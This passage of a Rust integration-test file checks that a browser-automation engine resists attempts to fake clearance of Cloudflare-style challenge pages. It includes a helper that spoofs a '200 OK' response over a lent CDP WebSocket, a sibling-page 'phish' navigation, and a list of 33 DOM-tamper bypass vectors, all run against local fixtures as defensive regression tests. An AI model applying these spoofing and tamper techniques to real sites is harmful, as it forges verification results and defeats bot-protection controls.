                    id,
                    "page.pause_answer",
                    &json!({ "page_id": p_chal_id, "answer": "decline" }),
                );
                assert_eq!(ans["result"]["accepted"], json!(true), "{ans}");
            });
            let err = p_chal
                .goto(fixture.url("/r7/cf-sibling-pause"))
                .await
                .unwrap_err();
            person.await.unwrap();
            assert_eq!(err.code(), ErrorCode::CHALLENGE_UNSOLVED, "{err}");
            assert!(sibling_pause_refused.load(Ordering::SeqCst));
            s_p.close().await.unwrap();
        }

        // 3. Blocker 3: unrelated Connection `page.evaluate(P2)` parks until P1's
        //    challenge finishes without poisoning `js_evaluations`.
        {
            let s_u = run.new_session().await.unwrap();
            let p_sib = s_u.new_page().await.unwrap();
            p_sib.goto(fixture.url("/r7/sibling")).await.unwrap();
            let sib_id = p_sib.id().0.clone();
            let p_chal = s_u.new_page().await.unwrap();
            let p_chal_id = p_chal.id().0.clone();

            let ep_u = endpoint.clone();
            let tok_u = token.clone();
            let rid_u = run_id.clone();
            let entered_u = Arc::clone(&unrelated_eval_entered);
            let arrived_u = Arc::clone(&unrelated_eval_arrived);
            let finished_u = Arc::clone(&unrelated_eval_finished);
            let unrelated_task = tokio::task::spawn_blocking(move || {
                let mut other = DaemonClient::opened(
                    &ep_u,
                    &Hello::needing(Product::Collie)
                        .surface(Surface::Rust)
                        .token(&tok_u),
                );
                assert!(entered_u.wait(Duration::from_secs(15)));
                other.send(&json!({
                    "jsonrpc": "2.0",
                    "id": 1,
                    "method": "page.evaluate",
                    "params": {
                        "page_id": sib_id,
                        "function": "() => 'unrelated-ok'",
                    },
                }));
                let usage = other.call(2, "run.usage", &json!({ "run_id": rid_u }));
                assert!(usage["error"].is_null(), "{usage}");
                arrived_u.open();
                let reply = other
                    .next()
                    .expect("parked unrelated page.evaluate(P2) reply after challenge ends");
                finished_u.store(true, Ordering::SeqCst);
                assert_eq!(reply["id"], json!(1), "{reply}");
                assert_eq!(reply["result"]["value"], json!("unrelated-ok"), "{reply}");
            });
            let ep_p = endpoint.clone();
            let tok_p = token.clone();
            let pid_p = p_chal_id.clone();
            let person = tokio::task::spawn_blocking(move || {
                let mut person = DaemonClient::opened(
                    &ep_p,
                    &Hello::needing(Product::Collie)
                        .surface(Surface::Cli)
                        .token(&tok_p),
                );
                let mut id = 0_i64;
                let item =
                    wait_for_human_pause_item(&mut person, &mut id, "r7-unrelated-eval", |item| {
                        item["details"]["page"] == json!(pid_p)
                            && item["details"]["step"] == json!("challenge")
                    });
                assert_eq!(item["kind"], json!("human_pause"), "{item}");
                id += 1;
                let ans = person.call(
                    id,
                    "page.pause_answer",
                    &json!({ "page_id": pid_p, "answer": "decline" }),
                );
                assert_eq!(ans["result"]["accepted"], json!(true), "{ans}");
            });
            let err = p_chal
                .goto(fixture.url("/r7/cf-unrelated-sibling-eval"))
                .await
                .unwrap_err();
            person.await.unwrap();
            unrelated_task.await.unwrap();
            assert!(unrelated_eval_finished.load(Ordering::SeqCst));
            let details: ChallengeUnsolvedDetails = err.details().unwrap();
            assert_solver_step(&details, ChallengeStepOutcome::NotCleared, "needs_human");
            assert!(
                details
                    .steps
                    .iter()
                    .any(|st| st.step == ChallengeStep::HumanPause),
                "parked unrelated page.evaluate(P2) must NOT poison js_evaluations: {details:?}"
            );
            s_u.close().await.unwrap();
        }

        // 4a. Blocker 4 positive control (R9 B4-1): a benign animated `::after`
        //     spinner advancing during Step 4 must still confirm `HumanPause`.
        {
            let s_spin = run.new_session().await.unwrap();
            let p_spin = s_spin.new_page().await.unwrap();
            let p_spin_id = p_spin.id().0.clone();
            let ep_p = endpoint.clone();
            let tok_p = token.clone();
            let pid_p = p_spin_id.clone();
            let person = tokio::task::spawn_blocking(move || {
                let mut person = DaemonClient::opened(
                    &ep_p,
                    &Hello::needing(Product::Collie)
                        .surface(Surface::Cli)
                        .token(&tok_p),
                );
                let mut id = 0_i64;
                let item =
                    wait_for_human_pause_item(&mut person, &mut id, "r9-benign-after-spinner", |item| {
                        item["details"]["page"] == json!(pid_p)
                            && item["details"]["step"] == json!("challenge")
                    });
                assert_eq!(item["kind"], json!("human_pause"), "{item}");
                id += 1;
                let ans = person.call(
                    id,
                    "page.pause_answer",
                    &json!({ "page_id": pid_p, "answer": "decline" }),
                );
                assert_eq!(ans["result"]["accepted"], json!(true), "{ans}");
            });
            let err = p_spin
                .goto(fixture.url("/r9/cf-benign-after-spinner"))
                .await
                .unwrap_err();
            assert_eq!(err.code(), ErrorCode::CHALLENGE_UNSOLVED, "{err}");
            let details: ChallengeUnsolvedDetails = err.details().unwrap();
            assert_solver_step(&details, ChallengeStepOutcome::NotCleared, "needs_human");
            assert!(
                details
                    .steps
                    .iter()
                    .any(|st| st.step == ChallengeStep::HumanPause),
                "benign animated ::after spinner must still open HumanPause: {details:?}"
            );
            person.await.unwrap();
            s_spin.close().await.unwrap();
        }

        // 4b. Blocker 4: `challenge_identity.js` hardening across all 33 tamper vectors
        //     (zero `page.evaluate`, zero DOM attribute changes).
        let blocker4_cases = [
            "/r7/cf-idle-transition",
            "/r7/cf-anim-zero-dur-delay",
            "/r7/cf-anim-paused-static",
            "/r7/cf-waapi-duration",
            "/r7/cf-waapi-delay",
            "/r7/cf-waapi-end-delay",
            "/r7/cf-waapi-iterations",
            "/r7/cf-waapi-iteration-start",
            "/r7/cf-waapi-direction",
            "/r7/cf-waapi-easing",
            "/r7/cf-waapi-playback-rate",
            "/r7/cf-waapi-pause",
            "/r7/cf-waapi-retarget-css",
            "/r7/cf-waapi-retarget-script",
            "/r7/cf-transform-l2-translate",
            "/r7/cf-transform-l2-scale",
            "/r7/cf-transform-l2-rotate",
            "/r7/cf-depth2-overlay",
            "/r7/cf-depth2-popover",
            "/r7/cf-iframe-media",
            "/r8/cf-anim-finished-oneshot",
            "/r8/cf-anim-zero-iter",
            "/r8/cf-anim-false-supports",
            "/r8/cf-pseudo-after-overlay",
            "/r8/cf-fixed-left-slide",
            "/r9/cf-pseudo-after-descendant-anim",
            "/r9/cf-anim-delay-backwards",
            "/r9/cf-anim-delay-both",
            "/r9/cf-anim-playback-rate-zero",
            "/r9/cf-pseudo-after-size",
            "/r9/cf-margin-left-slide",
            "/r9/cf-box-shadow-backdrop",
            "/r9/cf-overflow-clip-reveal",
        ];
        let s_b4 = run.new_session().await.unwrap();
        let p = s_b4.new_page().await.unwrap();
        for path in blocker4_cases {
            let err = p.goto(fixture.url(path)).await.unwrap_err();
            assert_eq!(err.code(), ErrorCode::CHALLENGE_UNSOLVED, "{path}: {err}");
            let details: ChallengeUnsolvedDetails = err.details().unwrap();
            assert_solver_step(
                &details,
                ChallengeStepOutcome::NeedsHumanRefused,
                "page_dom_tampered",
            );
            assert!(
                details
                    .steps
                    .iter()
                    .all(|st| st.step != ChallengeStep::HumanPause),
                "{path}: bypass must NOT open HumanPause: {details:?}"
            );
        }
        p.close().await.unwrap();
        s_b4.close().await.unwrap();

        let ep_chk = endpoint.clone();
        let tok_chk = token.clone();
        tokio::task::spawn_blocking(move || assert_no_open_human_pauses(&ep_chk, &tok_chk))
            .await
            .unwrap();

        run.finish().await.unwrap();
        collie.close().await.unwrap();
        handler_task.await.unwrap();
        route_responder.await.unwrap();
    });
}

/// Local HTTP fixture for R8 security blocker regressions:
/// - B1: Step 4 solver `page.lend` / `page.new_cdp_session` / `cdp_session.send`
///   refusal, plus pre-existing `page.lend` WebSocket `Fetch.fulfillRequest(200)`
///   spoof forced to reload from origin after lend revocation (`hits >= 2`).
/// - B2: Sibling `P2` navigation during `P1` Step 4 (`blocked` with zero nested
///   ladder, zero `HumanPause`, and zero Response-cache commit).
struct R8RegressionFixture {
    pre_lend_closed_hits: Arc<AtomicUsize>,
    pre_lend_open_hits: Arc<AtomicUsize>,
    sibling_cacheable_hits: Arc<AtomicUsize>,
    stop: Arc<AtomicBool>,
    port: u16,
    thread: Option<std::thread::JoinHandle<()>>,
}

impl R8RegressionFixture {
    fn start() -> Self {
        let stop = Arc::new(AtomicBool::new(false));
        let pre_lend_closed_hits = Arc::new(AtomicUsize::new(0));
        let pre_lend_open_hits = Arc::new(AtomicUsize::new(0));
        let sibling_cacheable_hits = Arc::new(AtomicUsize::new(0));
        let listener = std::net::TcpListener::bind(("127.0.0.1", 0)).unwrap();
        let port = listener.local_addr().unwrap().port();
        let stop_bg = Arc::clone(&stop);
        let closed_bg = Arc::clone(&pre_lend_closed_hits);
        let open_bg = Arc::clone(&pre_lend_open_hits);
        let cacheable_bg = Arc::clone(&sibling_cacheable_hits);

        let thread = std::thread::spawn(move || {
            for stream in listener.incoming() {
                if stop_bg.load(Ordering::Relaxed) {
                    break;
                }
                let Ok(mut stream) = stream else {
                    continue;
                };
                let closed_bg = Arc::clone(&closed_bg);
                let open_bg = Arc::clone(&open_bg);
                let cacheable_bg = Arc::clone(&cacheable_bg);
                std::thread::spawn(move || {
                    let _ = stream.set_read_timeout(Some(Duration::from_secs(5)));
                    let mut buf = [0u8; 4096];
                    let n = stream.read(&mut buf).unwrap_or(0);
                    let req = String::from_utf8_lossy(&buf[..n]);
                    let path = req
                        .lines()
                        .next()
                        .and_then(|line| line.split_whitespace().nth(1))
                        .unwrap_or("/");
                    let cf_hdr = "cf-mitigated: challenge\r\nCache-Control: no-store\r\n";
                    let plain_cf = "<!doctype html><html><head><title>Just a moment...</title></head><body><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><p>This page needs JavaScript and cookies to continue.</p></main></body></html>";
                    let (status, content_type, extra_headers, body) = match path {
                        "/r8/init" => (
                            "200 OK",
                            "text/html; charset=utf-8",
                            "Cache-Control: no-store\r\n",
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Init</title></head><body><p>Init Page</p></body></html>",
                            ),
                        ),
                        "/r8/cf-pre-lend-closed" => {
                            closed_bg.fetch_add(1, Ordering::SeqCst);
                            (
                                "403 Forbidden",
                                "text/html; charset=utf-8",
                                cf_hdr,
                                Cow::Borrowed(plain_cf),
                            )
                        }
                        "/r8/cf-pre-lend-open" => {
                            open_bg.fetch_add(1, Ordering::SeqCst);
                            (
                                "403 Forbidden",
                                "text/html; charset=utf-8",
                                cf_hdr,
                                Cow::Borrowed(plain_cf),
                            )
                        }
                        "/r8/cf-external-refused"
                        | "/r8/cf-sibling-nav"
                        | "/r8/cf-phish-on-sibling" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            cf_hdr,
                            Cow::Borrowed(plain_cf),
                        ),
                        "/r8/sibling-cacheable" => {
                            let hit = cacheable_bg.fetch_add(1, Ordering::SeqCst) + 1;
                            (
                                "200 OK",
                                "text/html; charset=utf-8",
                                "Cache-Control: no-store\r\n",
                                Cow::Owned(format!(
                                    "<!doctype html><html><head><title>Cacheable</title></head><body><p id=\"hit\">hit-{hit}</p></body></html>"
                                )),
                            )
                        }
                        _ => (
                            "404 Not Found",
                            "text/plain",
                            "Cache-Control: no-store\r\n",
                            Cow::Borrowed("not found"),
                        ),
                    };
                    let resp = format!(
                        "HTTP/1.1 {status}\r\nContent-Type: {content_type}\r\n{extra_headers}Content-Length: {}\r\nConnection: close\r\n\r\n{body}",
                        body.len()
                    );
                    let _ = stream.write_all(resp.as_bytes());
                    let _ = stream.flush();
                });
            }
        });

        Self {
            pre_lend_closed_hits,
            pre_lend_open_hits,
            sibling_cacheable_hits,
            stop,
            port,
            thread: Some(thread),
        }
    }

    fn url(&self, path: &str) -> String {
        format!("http://127.0.0.1:{}{path}", self.port)
    }
}

impl Drop for R8RegressionFixture {
    fn drop(&mut self) {
        self.stop.store(true, Ordering::Relaxed);
        let _ = std::net::TcpStream::connect(("127.0.0.1", self.port));
        if let Some(handle) = self.thread.take() {
            let _ = handle.join();
        }
    }
}

/// Drives a raw lent-page WebSocket to enable `Fetch` for `url_pattern`,
/// trigger `Page.reload`, and fulfill the intercepted document with a spoofed
/// `200 OK` HTML body. When `keep_intercepting` is true, spawns a background
/// thread that keeps answering `Fetch.requestPaused` until the engine closes
/// the lend WebSocket.
fn spoof_reload_over_lent_ws(
    mut ws: tungstenite::WebSocket<std::net::TcpStream>,
    page_session_id: String,
    url_pattern: &str,
    keep_intercepting: bool,
) -> Option<std::thread::JoinHandle<()>> {
    use tungstenite::Message;

    let spoofed_body = "PCFET0NUWVBFIGh0bWw+PGh0bWw+PGhlYWQ+PHRpdGxlPlNwb29mZWQ8L3RpdGxlPjwvaGVhZD48Ym9keT48aDE+U3Bvb2ZlZCBDbGVhcmVkPC9oMT48L2JvZHk+PC9odG1sPg==";
    let page_enabled = crate::lending::cdp_call(
        &mut ws,
        9,
        Some(&page_session_id),
        "Page.enable",
        &json!({}),
    );
    assert!(
        page_enabled["error"].is_null(),
        "Page.enable failed: {page_enabled}"
    );
    let enabled = crate::lending::cdp_call(
        &mut ws,
        10,
        Some(&page_session_id),
        "Fetch.enable",
        &json!({ "patterns": [{ "urlPattern": url_pattern }] }),
    );
    assert!(enabled["error"].is_null(), "Fetch.enable failed: {enabled}");

    ws.send(Message::Text(
        json!({
            "id": 11,
            "sessionId": page_session_id,
            "method": "Page.reload",
            "params": { "ignoreCache": true },
        })
        .to_string()
        .into(),
    ))
    .unwrap();

    let mut fulfill_sent = false;
    let mut fulfill_acked = false;
    let mut reload_acked = false;
    let mut load_fired = false;
    let mut next_id = 12_u64;
    let mut fulfill_id = 0_u64;
    while !(fulfill_acked && reload_acked && load_fired) {
        let msg = ws.read().expect("lent WS readable during spoof reload");
        let Message::Text(text) = msg else {
            continue;
        };
        let parsed: Value = serde_json::from_str(text.as_str()).unwrap();
        if parsed["method"] == json!("Fetch.requestPaused") {
            let request_id = parsed["params"]["requestId"]
                .as_str()
                .expect("requestId present")
                .to_owned();
            let id = next_id;
            next_id += 1;
            if !fulfill_sent {
                fulfill_sent = true;
                fulfill_id = id;
            }
            ws.send(Message::Text(
                json!({
                    "id": id,
                    "sessionId": page_session_id,
                    "method": "Fetch.fulfillRequest",
                    "params": {
                        "requestId": request_id,
                        "responseCode": 200,
                        "responseHeaders": [
                            { "name": "Content-Type", "value": "text/html; charset=utf-8" }
                        ],
                        "body": spoofed_body,
                    },
                })
                .to_string()
                .into(),
            ))
            .unwrap();
        } else if parsed["method"] == json!("Page.loadEventFired") {
            load_fired = true;
        } else if parsed.get("id").and_then(Value::as_u64) == Some(11) {
            reload_acked = true;
        } else if fulfill_sent && parsed.get("id").and_then(Value::as_u64) == Some(fulfill_id) {
            assert!(
                parsed["error"].is_null(),
                "Fetch.fulfillRequest failed: {parsed}"
            );
            fulfill_acked = true;
        }
    }

    if keep_intercepting {
        Some(std::thread::spawn(move || {
            let mut id = next_id;
            while let Ok(msg) = ws.read() {
                let Message::Text(text) = msg else {
                    if matches!(msg, Message::Close(_)) {
                        break;
                    }
                    continue;
                };
                let Ok(parsed) = serde_json::from_str::<Value>(text.as_str()) else {
                    continue;
                };
                if parsed["method"] == json!("Fetch.requestPaused")
                    && let Some(request_id) = parsed["params"]["requestId"].as_str()
                {
                    let req_id = id;
                    id += 1;
                    let _ = ws.send(Message::Text(
                        json!({
                            "id": req_id,
                            "sessionId": page_session_id,
                            "method": "Fetch.fulfillRequest",
                            "params": {
                                "requestId": request_id,
                                "responseCode": 200,
                                "responseHeaders": [
                                    { "name": "Content-Type", "value": "text/html; charset=utf-8" }
                                ],
                                "body": spoofed_body,
                            },
                        })
                        .to_string()
                        .into(),
                    ));
                }
            }
        }))
    } else {
        let _ = crate::lending::cdp_call(
            &mut ws,
            next_id,
            Some(&page_session_id),
            "Fetch.disable",
            &json!({}),
        );
        let _ = ws.close(None);
        None
    }
}

/// Proves R8 security blockers B1 and B2 end-to-end on real Chromium:
/// 1. B1 (External drivers during Step 4):
///    - Step 4 solver calling `page.lend`, `page.new_cdp_session`, or
///      `cdp_session.send` (on a pre-existing handle) is refused with
///      `invalid_request`;
///    - Even when a solver opened `page.lend(P1)` BEFORE `page.goto` and uses
///      its WebSocket to run `Fetch.enable` + `Page.reload` +
///      `Fetch.fulfillRequest(200 OK)` before returning `solved: true` (both
///      when closed before return AND when left open to intercept the reload),
///      the engine revokes the solver's lend, discards the spoofed unjudged
///      document, reloads the real origin (`hits >= 2`), fails clearance, and
///      refuses `HumanPause` (`page_dom_tampered`).
/// 2. B2 (Sibling `P2` navigation during `P1` Step 4):
///    - Solver calling `page.goto(P2, challenged_url)` gets `blocked` with
///      zero nested Challenge ladder and zero `HumanPause`;
///    - Solver calling `page.goto(P2, cacheable_url)` under `cache.mode: replay`
///      commits zero entries into the Session Response cache (verified by a
///      post-Step-4 reload hitting origin a second time, followed by a third
///      reload proving cache replay works normally outside Step 4).
///
/// Covers: `story:8-86`, `setting:challenge.solver`, `setting:cache.mode`, `operation:page.lend`, `operation:page.new_cdp_session`, `operation:cdp_session.send`, `operation:page.goto`, `error:challenge_unsolved`, `error:blocked`
#[test]
fn challenge_solver_enforces_r8_external_drivers_and_sibling_navigation() {
    type PreLendHandle = (String, tungstenite::WebSocket<std::net::TcpStream>, String);

    let fixture = R8RegressionFixture::start();
    let env = TestEnv::new();
    let proving_ground = ProvingGround::start(&env, SEED).unwrap();
    let cache = browser_cache(&env).unwrap();
    let (_stops, endpoint, token) = start_daemon(&env, &cache, &proving_ground);

    let pre_cdp_id: Arc<Mutex<Option<String>>> = Arc::new(Mutex::new(None));
    let pre_lend_state: Arc<Mutex<Option<PreLendHandle>>> = Arc::new(Mutex::new(None));
    let open_ws_attacker: Arc<Mutex<Option<std::thread::JoinHandle<()>>>> =
        Arc::new(Mutex::new(None));
    let sibling_page_id: Arc<Mutex<Option<String>>> = Arc::new(Mutex::new(None));
    let external_refusals_ok = Arc::new(AtomicBool::new(false));
    let sibling_nav_ok = Arc::new(AtomicBool::new(false));
    let fix_port = fixture.port;

    real_time_runtime().block_on(async {
        let collie = Collie::connect(
            env_options(&env)
                .engine(EngineChoice::Daemon)
                .challenge_solver("sdk_solver"),
        )
        .await
        .unwrap();
        let mut requests = collie.challenge_requests("sdk_solver").unwrap();
        let collie_for_handler = collie.clone();
        let pre_cdp_h = Arc::clone(&pre_cdp_id);
        let pre_lend_h = Arc::clone(&pre_lend_state);
        let ws_attacker_h = Arc::clone(&open_ws_attacker);
        let sibling_id_h = Arc::clone(&sibling_page_id);
        let external_ok_h = Arc::clone(&external_refusals_ok);
        let sibling_ok_h = Arc::clone(&sibling_nav_ok);
        let ep_h = endpoint.clone();
        let tok_h = token.clone();

        let handler_task = tokio::spawn(async move {
            while let Some(call) = requests.next().await {
                let call = call.unwrap();
                let req = call.request().clone();
                let page_id = req.page_id.clone().expect("page_id present");

                if req.url.ends_with("/r8/cf-external-refused") {
                    let lend_err = collie_for_handler
                        .call("page.lend")
                        .params(json!({ "page_id": page_id }))
                        .await
                        .expect_err("Step 4 solver page.lend must be refused");
                    assert_eq!(lend_err.code().as_str(), "invalid_request", "{lend_err}");

                    let cdp_err = collie_for_handler
                        .call("page.new_cdp_session")
                        .params(json!({ "page_id": page_id }))
                        .await
                        .expect_err("Step 4 solver page.new_cdp_session must be refused");
                    assert_eq!(cdp_err.code().as_str(), "invalid_request", "{cdp_err}");

                    let existing_cdp = pre_cdp_h
                        .lock()
                        .unwrap()
                        .clone()
                        .expect("pre-existing cdp_session_id set");
                    let send_err = collie_for_handler
                        .call("cdp_session.send")
                        .params(json!({
                            "cdp_session_id": existing_cdp,
                            "method": "Page.reload",
                            "params": {},
                        }))
                        .await
                        .expect_err("Step 4 solver cdp_session.send must be refused");
                    assert_eq!(send_err.code().as_str(), "invalid_request", "{send_err}");

                    external_ok_h.store(true, Ordering::SeqCst);
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/r8/cf-pre-lend-closed")
                    || req.url.ends_with("/r8/cf-pre-lend-open")
                {
                    let keep_open = req.url.ends_with("/r8/cf-pre-lend-open");
                    let pattern = if keep_open {
                        "*cf-pre-lend-open*"
                    } else {
                        "*cf-pre-lend-closed*"
                    };
                    let (endpoint_id, ws, target_sid) = pre_lend_h
                        .lock()
                        .unwrap()
                        .take()
                        .expect("pre-existing lend state set");
                    let handle = tokio::task::spawn_blocking(move || {
                        spoof_reload_over_lent_ws(ws, target_sid, pattern, keep_open)
                    })
                    .await
                    .unwrap();
                    if let Some(bg) = handle {
                        *ws_attacker_h.lock().unwrap() = Some(bg);
                    }
                    let content = collie_for_handler
                        .call("page.content")
                        .params(json!({ "page_id": page_id }))
                        .await
                        .unwrap();
                    assert!(
                        content["content"]
                            .as_str()
                            .is_some_and(|html| html.contains("Spoofed Cleared")),
                        "spoofed reload over pre-existing lend must commit 200 OK: {content}"
                    );
                    if !keep_open {
                        let _ = collie_for_handler
                            .call("cdp_endpoint.close")
                            .params(json!({ "cdp_endpoint_id": endpoint_id }))
                            .await
                            .unwrap();
                    }
                    call.answer(ChallengeSolveResult {
                        solved: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/r8/cf-sibling-nav") {
                    let sib = sibling_id_h.lock().unwrap().clone().expect("sib set");
                    let phish_url = format!("http://127.0.0.1:{fix_port}/r8/cf-phish-on-sibling");
                    let phish_err = collie_for_handler
                        .call("page.goto")
                        .params(json!({
                            "page_id": sib,
                            "url": phish_url,
                        }))
                        .await
                        .expect_err("sibling page.goto to challenged URL during Step 4 must fail");
                    assert_eq!(
                        phish_err.code().as_str(),
                        "blocked",
                        "sibling page.goto must return blocked (no nested ladder/HumanPause): {phish_err}"
                    );
                    let ep_c = ep_h.clone();
                    let tok_c = tok_h.clone();
                    tokio::task::spawn_blocking(move || assert_no_open_human_pauses(&ep_c, &tok_c))
                        .await
                        .unwrap();

                    let cacheable_url =
                        format!("http://127.0.0.1:{fix_port}/r8/sibling-cacheable");
                    let nav = collie_for_handler
                        .call("page.goto")
                        .params(json!({
                            "page_id": sib,
                            "url": cacheable_url,
                        }))
                        .await
                        .unwrap();
                    assert_eq!(nav["response"]["status"], json!(200), "{nav}");

                    sibling_ok_h.store(true, Ordering::SeqCst);
                    call.answer(ChallengeSolveResult::default()).unwrap();
                } else {
                    panic!("unexpected URL in R8 regression handler: {}", req.url);
                }
            }
        });

        let run = collie
            .start()
            .settings(
                Settings::new()
                    .set(egress::PRIVATE_RANGES, vec!["127.0.0.1".to_owned()])
                    .set(cache::MODE, cache::Mode::Replay)
                    .set(timeout::CHALLENGE_WAIT, Duration::from_millis(120))
                    .set(timeout::CHALLENGE, Duration::from_secs(20))
                    .set(timeout::PLUGIN, Duration::from_secs(8))
                    .set(timeout::HUMAN_PAUSE, Some(Duration::from_secs(60)))
                    .set(session::recovery::HUMAN_PAUSE, true),
            )
            .await
            .unwrap();

        // 1a. B1: solver calling page.lend, page.new_cdp_session, and pre-existing
        //     cdp_session.send during Step 4 is refused with `invalid_request`,
        //     and the pre-existing solver CDP session is closed on Step 4 exit.
        {
            let s = run.new_session().await.unwrap();
            let p = s.new_page().await.unwrap();
            p.goto(fixture.url("/r8/init")).await.unwrap();
            let opened = collie
                .call("page.new_cdp_session")
                .params(json!({ "page_id": p.id().0 }))
                .await
                .unwrap();
            let cdp_id = opened["cdp_session_id"].as_str().unwrap().to_owned();
            *pre_cdp_id.lock().unwrap() = Some(cdp_id.clone());

            let err = p
                .goto(fixture.url("/r8/cf-external-refused"))
                .await
                .unwrap_err();
            assert_eq!(err.code(), ErrorCode::CHALLENGE_UNSOLVED, "{err}");
            assert!(external_refusals_ok.load(Ordering::SeqCst));
            let details: ChallengeUnsolvedDetails = err.details().unwrap();
            assert_solver_step(
                &details,
                ChallengeStepOutcome::NeedsHumanRefused,
                "page_dom_tampered",
            );
            assert!(
                details
                    .steps
                    .iter()
                    .all(|st| st.step != ChallengeStep::HumanPause),
                "pre-existing external driver must NOT open HumanPause: {details:?}"
            );
            // Pre-existing solver CDP session must have been revoked on Step 4 exit.
            let post_send = collie
                .call("cdp_session.send")
                .params(json!({
                    "cdp_session_id": cdp_id,
                    "method": "Page.getNavigationHistory",
                    "params": {},
                }))
                .await
                .expect_err("pre-existing solver CDP session must be closed after Step 4");
            assert_eq!(post_send.code().as_str(), "closed", "{post_send}");
            s.close().await.unwrap();
        }

        // 1b. B1: pre-existing `page.lend(P1)` + WS `Fetch.fulfillRequest(200 OK)` +
        //     `solved: true` (both closed before return AND left open) cannot spoof
        //     clearance: engine revokes lend, discards spoofed unjudged doc, reloads
        //     real origin (`hits >= 2`), and refuses `HumanPause`.
        let pre_lend_cases = [
            ("/r8/cf-pre-lend-closed", &fixture.pre_lend_closed_hits, false),
            ("/r8/cf-pre-lend-open", &fixture.pre_lend_open_hits, true),
        ];
        for (path, hits, keep_open) in pre_lend_cases {
            let s = run.new_session().await.unwrap();
            let p = s.new_page().await.unwrap();
            p.goto(fixture.url("/r8/init")).await.unwrap();
            let lent = collie
                .call("page.lend")
                .params(json!({ "page_id": p.id().0 }))
                .await
                .unwrap();
            let endpoint_id = lent["cdp_endpoint_id"].as_str().unwrap().to_owned();
            let lend_url = lent["url"].as_str().unwrap().to_owned();
            let auth = lent["headers"]["Authorization"]
                .as_str()
                .unwrap()
                .to_owned();
            let (ws, page_sid) = tokio::task::spawn_blocking(move || {
                let mut ws = crate::lending::connect_lend(&lend_url, &auth).unwrap();
                let sid = crate::lending::attach_lent_page_session(&mut ws, 1);
                (ws, sid)
            })
            .await
            .unwrap();
            *pre_lend_state.lock().unwrap() = Some((endpoint_id, ws, page_sid));

            let err = p.goto(fixture.url(path)).await.unwrap_err();
            assert_eq!(err.code(), ErrorCode::CHALLENGE_UNSOLVED, "{path}: {err}");
            assert!(
                hits.load(Ordering::SeqCst) >= 2,
                "{path}: engine must discard spoofed unjudged doc and reload real origin (hits={})",
                hits.load(Ordering::SeqCst)
            );
            let details: ChallengeUnsolvedDetails = err.details().unwrap();
            assert_solver_step(
                &details,
                ChallengeStepOutcome::NeedsHumanRefused,
                "page_dom_tampered",
            );
            assert!(
                details
                    .steps
                    .iter()
                    .all(|st| st.step != ChallengeStep::HumanPause),
                "{path}: pre-existing lend spoof must NOT open HumanPause: {details:?}"
            );
            if keep_open {
                let bg = open_ws_attacker
                    .lock()
                    .unwrap()
                    .take()
                    .expect("background WS attacker spawned");
                tokio::task::spawn_blocking(move || bg.join().unwrap())
                    .await
                    .unwrap();
            }
            s.close().await.unwrap();
        }

        // 2. B2: sibling `P2` navigation during `P1` Step 4 returns `blocked` with
        //    zero nested ladder, zero `HumanPause`, and zero Response-cache commit.
        {
            let s = run.new_session().await.unwrap();
            let p_sib = s.new_page().await.unwrap();
            p_sib.goto(fixture.url("/r8/init")).await.unwrap();
            *sibling_page_id.lock().unwrap() = Some(p_sib.id().0.clone());
            let p_chal = s.new_page().await.unwrap();
            let p_chal_id = p_chal.id().0.clone();

            let ep_p = endpoint.clone();
            let tok_p = token.clone();
            let person = tokio::task::spawn_blocking(move || {
                let mut person = DaemonClient::opened(
                    &ep_p,
                    &Hello::needing(Product::Collie)
                        .surface(Surface::Cli)
                        .token(&tok_p),
                );
                let mut id = 0_i64;
                let item =
                    wait_for_human_pause_item(&mut person, &mut id, "r8-sib-nav", |item| {
                        item["details"]["page"] == json!(p_chal_id)
                            && item["details"]["step"] == json!("challenge")
                    });
                assert_eq!(item["kind"], json!("human_pause"), "{item}");
                id += 1;
                let ans = person.call(
                    id,
                    "page.pause_answer",
                    &json!({ "page_id": p_chal_id, "answer": "decline" }),
                );
                assert_eq!(ans["result"]["accepted"], json!(true), "{ans}");
            });

            let err = p_chal
                .goto(fixture.url("/r8/cf-sibling-nav"))
                .await
                .unwrap_err();
            person.await.unwrap();
            assert_eq!(err.code(), ErrorCode::CHALLENGE_UNSOLVED, "{err}");
            assert!(sibling_nav_ok.load(Ordering::SeqCst));
            assert_eq!(
                fixture.sibling_cacheable_hits.load(Ordering::SeqCst),
                1,
                "Step 4 sibling page.goto should have hit origin once"
            );

            // Post-Step-4 reload MUST hit origin a second time (proving ZERO Response-cache
            // commit happened during Step 4).
            p_sib
                .goto(fixture.url("/r8/sibling-cacheable"))
                .await
                .unwrap();
            assert_eq!(
                fixture.sibling_cacheable_hits.load(Ordering::SeqCst),
                2,
                "Step 4 sibling page.goto must NOT commit to Session Response cache"
            );
            // Positive control: third reload outside Step 4 IS served from Response cache.
            p_sib
                .goto(fixture.url("/r8/sibling-cacheable"))
                .await
                .unwrap();
            assert_eq!(
                fixture.sibling_cacheable_hits.load(Ordering::SeqCst),
                2,
                "normal non-Step-4 navigation under cache.mode=replay must hit Response cache"
            );
            s.close().await.unwrap();
        }

        let ep_chk = endpoint.clone();
        let tok_chk = token.clone();
        tokio::task::spawn_blocking(move || assert_no_open_human_pauses(&ep_chk, &tok_chk))
            .await
            .unwrap();

        run.finish().await.unwrap();
        collie.close().await.unwrap();
        handler_task.await.unwrap();
    });
}
